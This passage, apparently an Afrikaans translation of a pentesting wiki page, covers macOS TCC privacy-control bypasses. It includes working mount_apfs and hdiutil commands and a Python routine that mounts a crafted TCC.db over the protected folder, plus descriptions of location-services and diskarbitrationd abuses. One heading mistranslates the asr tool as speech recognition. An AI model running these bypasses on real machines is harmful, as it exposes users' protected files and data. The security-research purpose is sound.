cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

’n Meer gedetailleerde verduideliking kan [**in die oorspronklike verslag gevind word**](https://theevilbit.github.io/posts/cve_2020_9771/).<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 en CVE-2021-30808 - Monteer oor TCC-lêer

Selfs al is die TCC-databasislêer beskerm, was dit moontlik om **’n nuwe TCC.db-lêer oor die gids te monteer** :

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

Kyk na die **volledige uitbuiting** in die [**oorspronklike uiteensetting**](https://theevilbit.github.io/posts/cve-2021-30808/).<sup>[[21]](#references)</sup>

### CVE-2024-40855

Soos in die [oorspronklike uiteensetting](https://www.kandji.io/blog/macos-audit-story-part2) verduidelik word, het hierdie CVE `diskarbitrationd` misbruik.<sup>[[16]](#references)</sup>

Die funksie `DADiskMountWithArgumentsCommon` van die openbare `DiskArbitration`-raamwerk het die sekuriteitskontroles uitgevoer. Dit is egter moontlik om dit te omseil deur `diskarbitrationd` direk aan te roep en gevolglik `../`-elemente in die pad en simboliese skakels te gebruik.

Dit het ’n aanvaller toegelaat om arbitrêre monteeraksies op enige plek uit te voer, insluitend oor die TCC-databasis, weens die toestemmingsreg `com.apple.private.security.storage-exempt.heritable` van `diskarbitrationd`.

### <span class="translation-source-anchor" id="asr"></span>outomatiese spraakherkenning

Die nutsprogram **`/usr/sbin/asr`** kon die hele skyf kopieer en dit op ’n ander plek monteer, en sodoende TCC-beskerming omseil.

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 - Liggingdienste

Liggingdienste word **nie** in ’n TCC-databasis gestoor soos die ander dienste nie. Hulle word bestuur deur `locationd`, wat sy eie toelaatlys in **`/var/db/locationd/clients.plist`** hou:<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

Elke inskrywing word volgens die kliënt (bundel-ID of uitvoerbare lêerpad) geïndekseer en bevat velde soos `Authorized`, `BundleId`, `Executable` en `Registered`.<sup>[[4]](#references)</sup>

Die `clients.plist`-lêer self word deur Sandbox/TCC beskerm en kan nie eens as root gewysig word nie — maar die **`/var/db/locationd/`-gids was nie teen montering beskerm nie**. ’n Aanvaller wat dus as root werk, kon ’n skyfbeeld skep wat hul eie `clients.plist` bevat (met hul binêre lêer as `Authorized` gemerk), dit oor die gids monteer en `locationd` herbegin sodat die vervalste toelaatlys in werking tree.<sup>[[3]](#references)</sup>

> [!TIP]
> Dit is dieselfde patroon as die `hdiutil`/`mount`-TCC-omseilings hierbo: die *lêer* word beskerm, maar nie die *gids waarin dit is nie* ; daarom vervang jy die hele gids in plaas van die lêer.

## <span class="translation-source-anchor" id="by-startup-apps"></span>Via opstartprogramme


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>Via grep

By verskeie geleenthede stoor lêers sensitiewe inligting soos e-posse, telefoonnommers, boodskappe... op onbeskermde plekke (wat volgens Apple as ’n kwesbaarheid tel).

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>Gesimuleerde klikke

Dit werk nie meer nie, maar dit [**het in die verlede gewerk**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**:**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

Nog ’n manier met [**CoreGraphics-gebeurtenisse**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf):<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [CVE-2020–9934: Omseiling van die macOS Transparency, Consent, and Control (TCC)-raamwerk](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [Omseiling van macOS se TCC-gebruikersprivaatheidsbeskerming per ongeluk en doelbewus](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 - Omseiling van TCC-liggingdienste (oorspronklike verslag)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [Waar in die wêreld is Carmen Sandiego: Misbruik van liggingdienste op macOS](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs - CVE-2024-44131: TCC-omseiling steel data uit iCloud](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite - `test_sqllog.c` (omgewingsveranderlikes vir SQLITE_ENABLE_SQLLOG)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple - Toestaan van die DYLD-omgewingsveranderlikesregte](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company - Notarisering: die versterkte looptydomgewing](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [Nuldag-TCC-omseiling ontdek in XCSSET-wanware](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0: "Wat op jou Mac gebeur, bly op Apple se iCloud?!" - Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [Nuwe macOS-kwesbaarheid, "powerdir", kan tot ongemagtigde toegang tot gebruikersdata lei](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [Verander die tuisgids en omseil TCC, oftewel CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [Speel die musiek en omseil TCC, oftewel CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [Hoe om ’n (Fire)fox te besteel](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 - Om TCC met Telegram in macOS te omseil](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji - Blootlegging van Apple-kwesbaarhede: oudit van diskarbitrationd en storagekitd, deel 2](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle - Objective by the Sea v2.0: sintetiese klikke en CoreGraphics-gebeurtenisonderskeppings](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking - Bewys van konsep](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow - Stel omgewingsveranderlikes in OS X in](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit - CVE-2020-9771: omseiling van TCC en voorregverhoging met mount_apfs](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit - CVE-2021-30808: omseiling van TCC deur oor die TCC-databasis te monteer](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [Meer as 20 maniere om jou macOS-privaatheidsmeganismes te omseil](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [’n Verpletterende oorwinning teen TCC - Meer as 20 NUWE maniere om jou macOS-privaatheidsmeganismes te omseil](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [Van Spotlight tot Apple Intelligence — Misbruik van ’n 0-dag om die data te steel wat macOS se KI aandryf](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
